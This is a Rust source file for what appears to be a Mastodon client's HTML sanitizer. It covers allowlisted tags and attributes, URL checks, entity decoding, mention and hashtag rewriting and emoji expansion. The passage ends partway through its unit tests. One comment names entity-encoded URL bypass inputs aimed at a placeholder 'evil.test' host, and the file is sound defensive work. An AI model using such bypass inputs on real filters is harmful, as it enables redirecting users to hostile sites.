//! Allowlist HTML sanitizer and safe custom-emoji substitution.
//!
//! Mastodon hands out HTML, and a server or client that prints it as text prints `<br>`.
//! Even when an instance is trusted for the reader's own account, federated statuses, bios,
//! and translations arrive from arbitrary remote servers; interpolating them raw into
//! `inner_html` would hand those servers this origin. `lol-html` rewrites the fragment with
//! an allowlist, so the result is markup this origin chose to keep rather than markup it
//! passed through.
//!
//! What survives is what a post or bio is made of: paragraphs, breaks, emphasis, links,
//! lists, quotes and inline images (custom emoji). Everything else goes, and so does every
//! attribute that is not in [`allowed`] — which removes `style`, `onclick`, and layout
//! classes from remote instances.

use lol_html::html_content::ContentType;
use lol_html::{RewriteStrSettings, doc_comments, doc_text, doctype, element, rewrite_str};

use crate::links::LinkHosts;
use nodus_client_core::model::{
    Account, Conversation, CustomEmoji, Notification, SearchResults, Status,
};

/// Elements a post or bio may keep. Anything not listed is removed together with its
/// content, so a `<script>` cannot survive as text either.
const KEEP: &[&str] = &[
    "p",
    "br",
    "a",
    "span",
    "strong",
    "em",
    "b",
    "i",
    "u",
    "s",
    "del",
    "ins",
    "code",
    "pre",
    "blockquote",
    "ul",
    "ol",
    "li",
    "h1",
    "h2",
    "h3",
    "h4",
    "img",
];

/// The attributes worth keeping, per element.
fn allowed(tag: &str, name: &str) -> bool {
    matches!(
        (tag, name),
        ("a", "href" | "class" | "rel" | "target" | "title")
            | (
                "img",
                "src" | "alt" | "class" | "title" | "width" | "height"
            )
            | (
                "span" | "p" | "code" | "pre" | "blockquote" | "ul" | "ol" | "li",
                "class"
            )
    )
}

/// Whether a URL is one this page is willing to link to or load as an image.
#[must_use]
pub fn safe_url(url: &str) -> bool {
    let trimmed = url.trim_start();
    if trimmed.chars().any(char::is_control) {
        return false;
    }
    let lower = trimmed.to_ascii_lowercase();
    lower.starts_with("https://")
        || lower.starts_with("http://")
        || (lower.starts_with('/') && !lower.starts_with("//") && !lower.starts_with("/\\"))
}

/// The path part of an absolute or root-relative URL and the query/fragment that follows it.
///
/// The suffix is returned separately so a rewritten local path can keep the query or
/// fragment the original link carried instead of silently dropping it.
fn url_path_and_suffix(url: &str) -> (&str, &str) {
    let trimmed = url.trim_start();
    let after_scheme = trimmed.split_once("://").map_or(trimmed, |(_, rest)| rest);
    let path_start = after_scheme
        .find(['/', '?', '#'])
        .unwrap_or(after_scheme.len());
    if after_scheme.as_bytes().get(path_start) != Some(&b'/') {
        return ("", "");
    }
    let path_and_rest = &after_scheme[path_start..];
    let end = path_and_rest
        .find(['?', '#'])
        .unwrap_or(path_and_rest.len());
    (&path_and_rest[..end], &path_and_rest[end..])
}

/// The path part of an absolute or root-relative URL, without its query or fragment.
fn url_path(url: &str) -> &str {
    url_path_and_suffix(url).0
}

/// The host part of an absolute HTTP(S) URL, without path, query or fragment.
fn url_host(url: &str) -> Option<&str> {
    let trimmed = url.trim_start();
    let (scheme, rest) = trimmed.split_once("://")?;
    if !scheme.eq_ignore_ascii_case("http") && !scheme.eq_ignore_ascii_case("https") {
        return None;
    }
    let authority = rest
        .split(['/', '?', '#'])
        .next()
        .unwrap_or_default()
        .trim();
    let host = authority
        .rsplit_once('@')
        .map_or(authority, |(_, host)| host);
    (!host.is_empty()).then_some(host)
}

fn has_class_token(class: &str, token: &str) -> bool {
    class.split_whitespace().any(|candidate| candidate == token)
}

/// Whether a safe URL names a path on this app's own origin rather than another site.
///
/// Those links are the app's screens, so the client router should follow them in place;
/// only links that leave the app open in a new tab.
fn is_internal_path(url: &str) -> bool {
    let trimmed = url.trim_start();
    trimmed.starts_with('/') && !trimmed.starts_with("//") && !trimmed.starts_with("/\\")
}

/// The single tag segment on a canonical `/tags/<tag>` path, if the path is exactly that.
///
/// A deeper path such as `/tags/rust/extra` is not a tag address; rewriting it to a local
/// tag path would merge an unrelated page into the tag screen.
fn hashtag_path(path: &str) -> Option<&str> {
    let tag = path.strip_prefix("/tags/")?.trim_end_matches('/');
    (!tag.is_empty() && !tag.contains('/')).then_some(tag)
}

/// Hosts that use `/@user` profile URLs without being Fediverse instances.
fn is_non_fediverse_at_host(host: &str) -> bool {
    let lower = host.to_ascii_lowercase();
    let bare = lower.strip_prefix("www.").unwrap_or(&lower);
    matches!(
        bare,
        "skeb.jp"
            | "youtube.com"
            | "tiktok.com"
            | "medium.com"
            | "threads.net"
            | "threads.com"
            | "instagram.com"
            | "x.com"
            | "twitter.com"
            | "reddit.com"
            | "twitch.tv"
            | "vimeo.com"
            | "pixiv.net"
            | "github.com"
            | "gitlab.com"
            | "substack.com"
            | "patreon.com"
            | "ko-fi.com"
            | "bsky.app"
            | "flickr.com"
            | "dribbble.com"
            | "behance.net"
            | "deviantart.com"
            | "soundcloud.com"
    )
}

/// Whether a link names a mention or a hashtag, read from its classes and canonical path.
///
/// Remote servers send their own classes on some links and none on others, and a client
/// that only matched the class would miss a mention in a Mastodon-compatible status that
/// wrote the handle path without one. Both signals are therefore checked: an existing
/// `mention`/`hashtag` token is preserved, and the canonical `/@handle` and single-segment
/// `/tags/<tag>` paths add the matching token.
fn link_role(class: &str, href: &str) -> (bool, bool) {
    let path = url_path(href);
    let path_is_mention =
        path.starts_with("/@") && url_host(href).is_none_or(|host| !is_non_fediverse_at_host(host));
    (
        has_class_token(class, "mention") || path_is_mention,
        has_class_token(class, "hashtag") || hashtag_path(path).is_some(),
    )
}

/// Rewrites a remote mention or hashtag link to the app's own handle or tag path.
///
/// Mastodon-compatible servers write mentions as `https://host/@name` and hashtags as
/// `https://host/tags/name`; keeping the reader on this origin lets the app route to the
/// profile or tag screen, while the handle path still names the instance it belongs to.
/// Query strings and fragments stay attached to the rewritten path. Ordinary external
/// links, and tag paths with extra segments, get no rewritten path.
fn local_role_href(href: &str, mention: bool, hashtag: bool) -> Option<String> {
    let (path, suffix) = url_path_and_suffix(href);
    if hashtag && let Some(tag) = hashtag_path(path) {
        return Some(format!("/tags/{tag}{suffix}"));
    }
    if mention && let Some(handle) = path.strip_prefix("/@") {
        let handle = handle.trim_end_matches('/');
        if !handle.is_empty() && !handle.contains('/') {
            if handle.contains('@') {
                return Some(format!("/@{handle}{suffix}"));
            }
            if let Some(host) = url_host(href) {
                return Some(format!("/@{handle}@{host}{suffix}"));
            }
        }
    }
    None
}

/// Writes a mention path with the link hosts in scope, preserving query and fragment.
///
/// The path may already carry an explicit host (from a remote `https://server/@name`
/// link), or be a bare in-origin `/@name` that belongs to the source instance the body
/// came from. Anything that is not a single-segment mention handle is left untouched.
fn rewrite_mention_href(href: &str, hosts: &LinkHosts) -> String {
    let (path, suffix) = url_path_and_suffix(href);
    let Some(handle) = path.strip_prefix("/@") else {
        return href.to_owned();
    };
    let handle = handle.trim_end_matches('/');
    if handle.is_empty() || handle.contains('/') {
        return href.to_owned();
    }
    format!("{}{suffix}", hosts.account_path(handle))
}

/// Marks a sanitised anchor as a mention or a hashtag so the theme can style it.
///
/// The token is appended rather than replacing the server's classes, so an author's other
/// safe classes survive.
fn mark_link_role(
    el: &mut lol_html::html_content::Element,
    class: &str,
    mention: bool,
    hashtag: bool,
) {
    if !mention && !hashtag {
        return;
    }

    let mut tokens: Vec<&str> = class.split_whitespace().collect();
    let mut added = false;
    if mention && !has_class_token(class, "mention") {
        tokens.push("mention");
        added = true;
    }
    if hashtag && !has_class_token(class, "hashtag") {
        tokens.push("hashtag");
        added = true;
    }
    if added {
        let _ = el.set_attribute("class", &tokens.join(" "));
    }
}

/// Escapes text for HTML attributes and text nodes.
#[must_use]
pub fn escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for character in text.chars() {
        match character {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            other => out.push(other),
        }
    }
    out
}

/// Decodes HTML character references in text that is validated or shown as plain text.
///
/// `lol_html` returns raw attribute values without decoding entities, so `/&#x2f;evil.test`,
/// `/&sol;evil.test`, and `/&#92;evil.test` would otherwise look like single-leading-slash
/// paths to [`safe_url`]; a sidebar preview also needs `&amp;` read as `&` instead of being
/// printed as written. Unknown references stay as they arrived.
#[must_use]
pub fn decode_html_entities(input: &str) -> String {
    if !input.contains('&') {
        return input.to_owned();
    }
    let mut out = String::with_capacity(input.len());
    let mut index = 0_usize;
    let bytes = input.as_bytes();

    while index < bytes.len() {
        if bytes[index] != b'&' {
            let ch = input[index..].chars().next().expect("valid utf8");
            out.push(ch);
            index += ch.len_utf8();
            continue;
        }
        if let Some((decoded, consumed)) = decode_entity_at(&input[index..]) {
            out.push(decoded);
            index += consumed;
        } else {
            out.push('&');
            index += 1;
        }
    }
    out
}

fn decode_entity_at(rest: &str) -> Option<(char, usize)> {
    let after_amp = rest.strip_prefix('&')?;
    if let Some(after_hash) = after_amp.strip_prefix('#') {
        let (radix, digits_str, prefix_len) = if let Some(hex) = after_hash.strip_prefix(['x', 'X'])
        {
            (16_u32, hex, 3_usize)
        } else {
            (10_u32, after_hash, 2_usize)
        };
        let digit_bytes = digits_str
            .bytes()
            .take_while(|byte| match radix {
                16 => byte.is_ascii_hexdigit(),
                _ => byte.is_ascii_digit(),
            })
            .count();
        if digit_bytes == 0 {
            return None;
        }
        let value = u32::from_str_radix(&digits_str[..digit_bytes], radix)
            .ok()
            .filter(|&code| code != 0)
            .and_then(char::from_u32)
            .unwrap_or('\u{FFFD}');
        let semi = usize::from(digits_str.as_bytes().get(digit_bytes) == Some(&b';'));
        return Some((value, prefix_len + digit_bytes + semi));
    }

    let semi = after_amp.find(';')?;
    let name = &after_amp[..semi];
    if name.is_empty() || !name.bytes().all(|byte| byte.is_ascii_alphanumeric()) {
        return None;
    }
    let decoded = match name {
        "sol" => '/',
        "bsol" => '\\',
        "colon" => ':',
        "apos" => '\'',
        "num" => '#',
        "quest" => '?',
        "commat" => '@',
        "percnt" => '%',
        "plus" => '+',
        "equals" => '=',
        "semi" => ';',
        "comma" => ',',
        "period" => '.',
        "excl" => '!',
        "lpar" => '(',
        "rpar" => ')',
        "lsqb" => '[',
        "rsqb" => ']',
        "lcub" => '{',
        "rcub" => '}',
        "lowbar" => '_',
        "hyphen" | "dash" => '-',
        "ast" => '*',
        "verbar" => '|',
        "tilde" => '~',
        _ if name.eq_ignore_ascii_case("tab") => '\t',
        _ if name.eq_ignore_ascii_case("newline") => '\n',
        _ if name.eq_ignore_ascii_case("amp") => '&',
        _ if name.eq_ignore_ascii_case("lt") => '<',
        _ if name.eq_ignore_ascii_case("gt") => '>',
        _ if name.eq_ignore_ascii_case("quot") => '"',
        _ if name.eq_ignore_ascii_case("nbsp") => '\u{00A0}',
        _ => return None,
    };
    Some((decoded, 1 + semi + 1))
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum ScanState {
    Data,
    TagOpen,
    EndTag,
    TagName,
    BeforeAttrName,
    AttrName,
    AfterAttrName,
    BeforeAttrValue,
    AttrValueDouble,
    AttrValueSingle,
    AttrValueUnquoted,
    SelfClosing,
}

impl ScanState {
    fn step(self, byte: u8) -> Self {
        match self {
            Self::Data | Self::AttrValueDouble | Self::AttrValueSingle => match self {
                Self::Data if byte == b'<' => Self::TagOpen,
                Self::AttrValueDouble if byte == b'"' => Self::BeforeAttrName,
                Self::AttrValueSingle if byte == b'\'' => Self::BeforeAttrName,
                _ => self,
            },
            _ if byte == b'>' => Self::Data,
            Self::SelfClosing => Self::BeforeAttrName.step(byte),
            Self::EndTag => Self::EndTag,
            Self::TagOpen => match byte {
                b'/' => Self::EndTag,
                _ if byte.is_ascii_alphabetic() => Self::TagName,
                _ => Self::BeforeAttrName,
            },
            Self::TagName => match byte {
                b'/' => Self::SelfClosing,
                b if b.is_ascii_whitespace() => Self::BeforeAttrName,
                _ => Self::TagName,
            },
            Self::BeforeAttrName | Self::AfterAttrName => match byte {
                b'=' if self == Self::AfterAttrName => Self::BeforeAttrValue,
                b'/' => Self::SelfClosing,
                b if b.is_ascii_whitespace() => self,
                _ => Self::AttrName,
            },
            Self::AttrName => match byte {
                b'/' => Self::SelfClosing,
                b'=' => Self::BeforeAttrValue,
                b if b.is_ascii_whitespace() => Self::AfterAttrName,
                _ => Self::AttrName,
            },
            Self::BeforeAttrValue => match byte {
                b'"' => Self::AttrValueDouble,
                b'\'' => Self::AttrValueSingle,
                b if b.is_ascii_whitespace() => Self::BeforeAttrValue,
                _ => Self::AttrValueUnquoted,
            },
            Self::AttrValueUnquoted => {
                if byte.is_ascii_whitespace() {
                    Self::BeforeAttrName
                } else {
                    Self::AttrValueUnquoted
                }
            }
        }
    }
}

/// Returns the byte offset of a trailing unclosed `<...` tag or open attribute quote at EOF.
fn find_unclosed_tag_start(html: &str) -> Option<usize> {
    let mut state = ScanState::Data;
    let mut tag_start = None;

    for (idx, byte) in html.bytes().enumerate() {
        let was_data = state == ScanState::Data;
        state = state.step(byte);
        if was_data && state != ScanState::Data {
            tag_start = Some(idx);
        } else if state == ScanState::Data {
            tag_start = None;
        }
    }

    (state != ScanState::Data).then_some(tag_start).flatten()
}

/// Rewrites a status body or account bio into markup this origin is willing to render.
///
/// On a rewrite error the escaped text is returned: a post that cannot be sanitised is
/// still readable, and reading beats a blank card.
#[must_use]
pub fn body(html: &str) -> String {
    body_with_hosts(html, &LinkHosts::default())
}

/// Sanitises a body and writes its mention links with the host rule in scope.
///
/// The sanitiser keeps the handle form on this origin. This pass then applies the same
/// `LinkHosts` rule the cards use: a bare `/@name` from another source instance is qualified
/// with that instance, while an account of the instance bare paths resolve against stays
/// bare.
#[must_use]
pub fn body_with_hosts(html: &str, hosts: &LinkHosts) -> String {
    let settings = RewriteStrSettings {
        document_content_handlers: vec![
            doctype!(|doctype| {
                doctype.remove();
                Ok(())
            }),
            doc_comments!(|comment| {
                comment.remove();
                Ok(())
            }),
            doc_text!(|chunk| {
                if chunk.as_str().contains('<') {
                    let escaped = chunk.as_str().replace('<', "&lt;");
                    chunk.replace(&escaped, ContentType::Html);
                }
                Ok(())
            }),
        ],
        element_content_handlers: vec![element!("*", |el| {
            let tag = el.tag_name();
            if !KEEP.contains(&tag.as_str()) {
                el.remove();
                return Ok(());
            }

            // Collected first: removing while iterating borrows the same element twice.
            let doomed: Vec<String> = el
                .attributes()
                .iter()
                .filter(|attribute| !allowed(&tag, &attribute.name()))
                .map(|attribute| attribute.name().clone())
                .collect();
            for name in doomed {
                el.remove_attribute(&name);
            }

            if tag == "a" {
                let href = el.get_attribute("href").unwrap_or_default();
                let decoded = decode_html_entities(&href);
                if decoded.is_empty() || !safe_url(&decoded) {
                    el.remove_attribute("href");
                } else {
                    let class = el.get_attribute("class").unwrap_or_default();
                    let (mention, hashtag) = link_role(&class, &decoded);
                    let rewritten = local_role_href(&decoded, mention, hashtag);
                    let candidate = rewritten.as_deref().unwrap_or(decoded.as_str());
                    let target = if mention && is_internal_path(candidate) {
                        rewrite_mention_href(candidate, hosts)
                    } else {
                        candidate.to_owned()
                    };
                    if target != decoded {
                        let _ = el.set_attribute("href", &escape(&target));
                    }
                    // A link out of this page opens in its own tab, and says so. Internal
                    // paths are this app's own screens, so they keep in-app routing.
                    let _ = el.set_attribute("rel", "nofollow noopener noreferrer");
                    if is_internal_path(&target) {
                        el.remove_attribute("target");
                    } else {
                        let _ = el.set_attribute("target", "_blank");
                    }
                    mark_link_role(el, &class, mention, hashtag);
                }
            }
            if tag == "img" {
                let src = el.get_attribute("src").unwrap_or_default();
                let decoded = decode_html_entities(&src);
                if decoded.is_empty() || !safe_url(&decoded) {
                    el.remove();
                    return Ok(());
                }
                let _ = el.set_attribute("loading", "lazy");
                let _ = el.set_attribute("referrerpolicy", "no-referrer");
                if el.get_attribute("alt").is_none() {
                    let _ = el.set_attribute("alt", "");
                }
            }
            Ok(())
        })],
        ..RewriteStrSettings::default()
    };

    match rewrite_str(html, settings) {
        Ok(mut rewritten) => {
            // `lol_html` emits unclosed `<...` tags/attributes at EOF as raw bytes without
            // running element handlers; drop any incomplete trailing tag so surrounding SSR
            // elements cannot close it into active markup.
            if let Some(unclosed_start) = find_unclosed_tag_start(&rewritten) {
                rewritten.truncate(unclosed_start);
            }
            rewritten
        }
        Err(_) => escape(html),
    }
}

/// Sanitises a status body and expands the custom emoji the status declares in text nodes.
#[must_use]
pub fn prepared(content: &str, emojis: &[CustomEmoji]) -> String {
    prepared_with_hosts(content, emojis, &LinkHosts::default())
}

/// Sanitises a body, writes mention links with the hosts in scope, and expands custom emoji.
#[must_use]
pub fn prepared_with_hosts(content: &str, emojis: &[CustomEmoji], hosts: &LinkHosts) -> String {
    let sanitized = body_with_hosts(content, hosts);
    let linked = linkify_bare_urls(&sanitized);
    let with_mentions = linkify_bare_mentions(&linked);
    with_emojis(&with_mentions, emojis)
}

/// Turns bare `@user@domain` mentions in text nodes into styled `<a class="mention" href="/@user@domain">`
/// links, skipping text already inside `<a>`, `<code>`, or `<pre>`.
fn linkify_bare_mentions(html: &str) -> String {
    if !html.contains('@') {
        return html.to_owned();
    }
    let mut out = String::with_capacity(html.len() + 32);
    let mut skip_depth: usize = 0;
    let mut rest = html;
    while !rest.is_empty() {
        if let Some(lt) = rest.find('<') {
            let text = &rest[..lt];
            if !text.is_empty() {
                if skip_depth == 0 {
                    linkify_mention_chunk(text, &mut out);
                } else {
                    out.push_str(text);
                }
            }
            let after_lt = &rest[lt..];
            let Some(gt) = after_lt.find('>') else {
                out.push_str(after_lt);
                break;
            };
            let tag = &after_lt[..=gt];
            let inner = tag[1..gt].trim_start();
            let is_close = inner.starts_with('/');
            let name = inner
                .trim_start_matches('/')
                .split(|c: char| c.is_whitespace() || c == '/')
                .next()
                .unwrap_or("");
            if name.eq_ignore_ascii_case("a")
                || name.eq_ignore_ascii_case("code")
                || name.eq_ignore_ascii_case("pre")
            {
                if is_close {
                    skip_depth = skip_depth.saturating_sub(1);
                } else if !tag.ends_with("/>") {
                    skip_depth += 1;
                }
            }
            out.push_str(tag);
            rest = &after_lt[gt + 1..];
        } else {
            if skip_depth == 0 {
                linkify_mention_chunk(rest, &mut out);
            } else {
                out.push_str(rest);
            }
            break;
        }
    }
    out
}

fn linkify_mention_chunk(text: &str, out: &mut String) {
    let bytes = text.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'@' && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric()) {
            let user_start = i + 1;
            let mut u = user_start;
            while u < bytes.len()
                && (bytes[u].is_ascii_alphanumeric() || matches!(bytes[u], b'_' | b'-' | b'.'))
            {
                u += 1;
            }
            if u > user_start && u < bytes.len() && bytes[u] == b'@' {
                let host_start = u + 1;
                let mut h = host_start;
                while h < bytes.len()
                    && (bytes[h].is_ascii_alphanumeric() || matches!(bytes[h], b'-' | b'.'))
                {
                    h += 1;
                }
                while h > host_start && bytes[h - 1] == b'.' {
                    h -= 1;
                }
                let host = &text[host_start..h];
                if host.contains('.') && host.len() >= 3 {
                    let handle = &text[user_start..h];
                    out.push_str("<a class=\"mention\" href=\"/@");
                    out.push_str(handle);
                    out.push_str("\">@");
                    out.push_str(handle);
                    out.push_str("</a>");
                    i = h;
                    continue;
                }
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
}

/// Turns bare `https://` / `http://` URLs in text nodes into clickable `<a href>` links,
/// skipping text already inside `<a>`, `<code>`, or `<pre>`.
fn linkify_bare_urls(html: &str) -> String {
    if !html.contains("http://") && !html.contains("https://") {
        return html.to_owned();
    }
    let mut out = String::with_capacity(html.len() + 32);
    let mut skip_depth: usize = 0;
    let mut rest = html;
    while !rest.is_empty() {
        if let Some(lt) = rest.find('<') {
            let text = &rest[..lt];
            if !text.is_empty() {
                if skip_depth == 0 {
                    if let Some(linked) = linkify_text_chunk(text) {
                        out.push_str(&linked);
                    } else {
                        out.push_str(text);
                    }
                } else {
                    out.push_str(text);
                }
            }
            let after_lt = &rest[lt..];
            let Some(gt) = after_lt.find('>') else {
                out.push_str(after_lt);
                break;
            };
            let tag = &after_lt[..=gt];
            let inner = tag[1..gt].trim_start();
            let is_close = inner.starts_with('/');
            let name = inner
                .trim_start_matches('/')
                .split(|c: char| c.is_whitespace() || c == '/')
                .next()
                .unwrap_or("");
            if name.eq_ignore_ascii_case("a")
                || name.eq_ignore_ascii_case("code")
                || name.eq_ignore_ascii_case("pre")
            {
                if is_close {
                    skip_depth = skip_depth.saturating_sub(1);
                } else if !tag.ends_with("/>") {
                    skip_depth += 1;
                }
            }
            out.push_str(tag);
            rest = &after_lt[gt + 1..];
        } else {
            if skip_depth == 0 {
                if let Some(linked) = linkify_text_chunk(rest) {
                    out.push_str(&linked);
                } else {
                    out.push_str(rest);
                }
            } else {
                out.push_str(rest);
            }
            break;
        }
    }
    out
}

fn linkify_text_chunk(text: &str) -> Option<String> {
    if !text.contains("http://") && !text.contains("https://") {
        return None;
    }
    let mut out = String::with_capacity(text.len() + 32);
    let mut rest = text;
    let mut changed = false;
    while let Some(pos) = find_scheme(rest) {
        out.push_str(&rest[..pos]);
        let candidate = &rest[pos..];
        let raw_end = candidate
            .find(|c: char| c.is_whitespace() || matches!(c, '<' | '>' | '"' | '\''))
            .unwrap_or(candidate.len());
        let mut url = &candidate[..raw_end];
        while let Some(last) = url.chars().last() {
            if matches!(last, '.' | ',' | '!' | '?' | ';' | ':')
                || (last == ')' && url.matches('(').count() < url.matches(')').count())
            {
                url = &url[..url.len() - last.len_utf8()];
            } else {
                break;
            }
        }
        if safe_url(url) && url.len() > "https://".len() {
            use std::fmt::Write as _;
            let escaped = escape(url);
            let _ = write!(
                out,
                "<a href=\"{escaped}\" rel=\"noopener noreferrer\" target=\"_blank\">{escaped}</a>"
            );
            changed = true;
            rest = &candidate[url.len()..];
        } else {
            out.push_str(&candidate[..raw_end]);
            rest = &candidate[raw_end..];
        }
    }
    if !changed {
        return None;
    }
    out.push_str(rest);
    Some(out)
}

fn find_scheme(s: &str) -> Option<usize> {
    match (s.find("https://"), s.find("http://")) {
        (Some(a), Some(b)) => Some(a.min(b)),
        (Some(a), None) => Some(a),
        (None, Some(b)) => Some(b),
        (None, None) => None,
    }
}

/// Escapes plain text and expands the custom emoji its author declared.
///
/// Display names arrive as plain text, never HTML, so the text is escaped before the
/// `:shortcode:` tokens are expanded. Without emoji the escaped text is the whole answer.
#[must_use]
pub fn text_with_emojis(text: &str, emojis: &[CustomEmoji]) -> String {
    let escaped = escape(text);
    if emojis.is_empty() || !escaped.contains(':') {
        return escaped;
    }
    with_emojis(&escaped, emojis)
}

/// Expands `:shortcode:` tokens inside HTML text nodes only, never inside tag attributes.
///
/// `html` must already have been sanitised by [`body`] or an escaping renderer such as
/// [`crate::mfm`]. Emoji URLs are checked with [`safe_url`], and replacement happens in a
/// single pass per text node so one emoji's attributes cannot match another emoji's token.
pub(crate) fn with_emojis(html: &str, emojis: &[CustomEmoji]) -> String {
    // Plain-name shortcodes come first: if both `:blob:` and `:blob@host:` exist, the
    // unqualified token still resolves to the unqualified emoji, while the canonical
    // host-qualified token resolves exactly. A host-qualified shortcode also answers the
    // legacy bare token when no plain emoji claims that name.
    let plain: Vec<&CustomEmoji> = emojis
        .iter()
        .filter(|emoji| !emoji.shortcode.is_empty() && !emoji.shortcode.contains('@'))
        .collect();
    let hosted: Vec<&CustomEmoji> = emojis
        .iter()
        .filter(|emoji| emoji.shortcode.contains('@'))
        .collect();
    let plain_names: std::collections::HashSet<&str> =
        plain.iter().map(|emoji| emoji.shortcode.as_str()).collect();
    let mut entries: Vec<(String, String)> = Vec::new();
    let mut push = |emoji: &CustomEmoji, token_shortcode: String| {
        let source = if emoji.url.is_empty() {
            emoji.static_url.as_deref().unwrap_or_default()
        } else {
            emoji.url.as_str()
        };
        if source.is_empty() || !safe_url(source) {
            return;
        }
        let token = format!(":{token_shortcode}:");
        let escaped_token = escape(&token);
        let proxied = crate::picture::remote_image(source);
        let escaped_source = escape(&proxied);
        let replacement = format!(
            "<img class=\"emoji inline-block h-[1.2em] min-w-[1.2em] w-auto align-[-0.2em]\" width=\"20\" height=\"20\" alt=\"{escaped_token}\" title=\"{escaped_token}\" loading=\"lazy\" decoding=\"async\" referrerpolicy=\"no-referrer\" src=\"{escaped_source}\">"
        );
        entries.push((token, replacement));
    };
    for emoji in &plain {
        push(emoji, emoji.shortcode.clone());
    }
    for emoji in &hosted {
        push(emoji, emoji.shortcode.clone());
        if let Some((name, _host)) = emoji.shortcode.split_once('@')
            && !name.is_empty()
            && !plain_names.contains(name)
        {
            push(emoji, name.to_owned());
        }
    }

    if entries.is_empty() || !html.contains(':') {
        return html.to_owned();
    }

    let mut text_buf = String::new();
    let mut buffered = false;
    let settings = RewriteStrSettings {
        document_content_handlers: vec![doc_text!(|chunk| {
            if !chunk.last_in_text_node() {
                text_buf.push_str(chunk.as_str());
                buffered = true;
                chunk.remove();
                return Ok(());
            }
            if buffered {
                text_buf.push_str(chunk.as_str());
                let raw_text = std::mem::take(&mut text_buf);
                buffered = false;
                let replaced = expand_emojis_in_text(&raw_text, &entries);
                chunk.replace(replaced.as_deref().unwrap_or(&raw_text), ContentType::Html);
            } else if let Some(replaced) = expand_emojis_in_text(chunk.as_str(), &entries) {
                chunk.replace(&replaced, ContentType::Html);
            }
            Ok(())
        })],
        ..RewriteStrSettings::default()
    };

    rewrite_str(html, settings).unwrap_or_else(|_| html.to_owned())
}

fn expand_emojis_in_text(text: &str, entries: &[(String, String)]) -> Option<String> {
    let mut out = String::new();
    let mut flushed = 0_usize;
    let mut pos = 0_usize;
    let mut changed = false;

    while let Some(rel) = text[pos..].find(':') {
        let colon = pos + rel;
        if let Some((token, replacement)) = entries
            .iter()
            .find(|(token, _)| text[colon..].starts_with(token.as_str()))
        {
            if !changed {
                out.reserve(text.len());
                changed = true;
            }
            out.push_str(&text[flushed..colon]);
            out.push_str(replacement);
            pos = colon + token.len();
            flushed = pos;
        } else {
            pos = colon + 1;
        }
    }

    if !changed {
        return None;
    }
    out.push_str(&text[flushed..]);
    Some(out)
}

/// Sanitises HTML fields on an [`Account`] in place.
pub fn sanitize_account(account: &mut Account) {
    account.note = body(&account.note);
}

/// Sanitises HTML fields on a [`Status`] (including nested `account` and `reblog`) in place.
pub fn sanitize_status(status: &mut Status) {
    status.content = body(&status.content);
    sanitize_account(&mut status.account);
    if let Some(reblog) = status.reblog.as_deref_mut() {
        sanitize_status(reblog);
    }
    if let Some(quote) = status.quote.as_deref_mut() {
        sanitize_status(quote);
    }
}

/// Sanitises HTML fields on a [`Notification`] in place.
pub fn sanitize_notification(notification: &mut Notification) {
    sanitize_account(&mut notification.account);
    if let Some(status) = notification.status.as_mut() {
        sanitize_status(status);
    }
}

/// Sanitises HTML fields on a [`Conversation`] in place.
pub fn sanitize_conversation(conversation: &mut Conversation) {
    for account in &mut conversation.accounts {
        sanitize_account(account);
    }
    if let Some(status) = conversation.last_status.as_mut() {
        sanitize_status(status);
    }
}

/// Sanitises HTML fields on [`SearchResults`] in place.
pub fn sanitize_search_results(results: &mut SearchResults) {
    for account in &mut results.accounts {
        sanitize_account(account);
    }
    for status in &mut results.statuses {
        sanitize_status(status);
    }
}

/// Percent-encodes a query-string value so `#` and `@` stay part of the parameter rather than
/// turning into fragments or delimiters.
#[must_use]
pub fn encode_query(text: &str) -> String {
    use std::fmt::Write as _;

    let mut encoded = String::with_capacity(text.len() + 4);
    for byte in text.bytes() {
        match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                encoded.push(char::from(byte));
            }
            _ => {
                let _ = write!(encoded, "%{byte:02X}");
            }
        }
    }
    encoded
}

#[cfg(test)]
mod tests {
    use super::*;

    fn emoji(shortcode: &str, url: &str) -> CustomEmoji {
        CustomEmoji {
            shortcode: shortcode.to_owned(),
            url: url.to_owned(),
            static_url: None,
        }
    }

    #[test]
    fn paragraphs_and_breaks_survive() {
        let html = body("<p>one</p><p>two<br />three</p>");
        assert!(html.contains("<p>one</p>"), "{html}");
        assert!(html.contains("<br"), "{html}");
    }

    #[test]
    fn links_get_rel_and_target() {
        let html = body("<p><a href=\"https://example.org/x\">x</a></p>");
        assert!(html.contains("href=\"https://example.org/x\""), "{html}");
        assert!(
            html.contains("rel=\"nofollow noopener noreferrer\""),
            "{html}"
        );
        assert!(html.contains("target=\"_blank\""), "{html}");
    }

    #[test]
    fn internal_links_stay_in_the_app_while_external_links_open_a_tab() {
        let internal = body("<p><a href=\"/tags/rust\">#rust</a></p>");
        assert!(!internal.contains("target=\"_blank\""), "{internal}");
        assert!(internal.contains("href=\"/tags/rust\""), "{internal}");

        let mention = body("<p><a href=\"/@alice@example.org\">@alice</a></p>");
        assert!(!mention.contains("target=\"_blank\""), "{mention}");

        let external = body("<p><a href=\"https://example.org/post\">link</a></p>");
        assert!(external.contains("target=\"_blank\""), "{external}");
        assert!(
            external.contains("href=\"https://example.org/post\""),
            "{external}"
        );
    }

    #[test]
    fn mention_and_hashtag_links_get_their_style_classes() {
        let mention = body("<p><a href=\"/@alice@example.org\">@alice</a></p>");
        assert!(mention.contains("class=\"mention\""), "{mention}");

        let remote_mention = body("<p><a href=\"https://example.org/@alice\">@alice</a></p>");
        assert!(
            remote_mention.contains("class=\"mention\""),
            "{remote_mention}"
        );

        let hashtag = body("<p><a href=\"/tags/rust\">#rust</a></p>");
        assert!(hashtag.contains("class=\"hashtag\""), "{hashtag}");

        let remote_hashtag = body("<p><a href=\"https://example.org/tags/rust\">#rust</a></p>");
        assert!(
            remote_hashtag.contains("class=\"hashtag\""),
            "{remote_hashtag}"
        );
    }

    #[test]
    fn remote_mentions_and_hashtags_are_rewritten_to_local_paths() {
        let mention = body("<p><a href=\"https://remote.example/@alice\">@alice</a></p>");
        assert!(
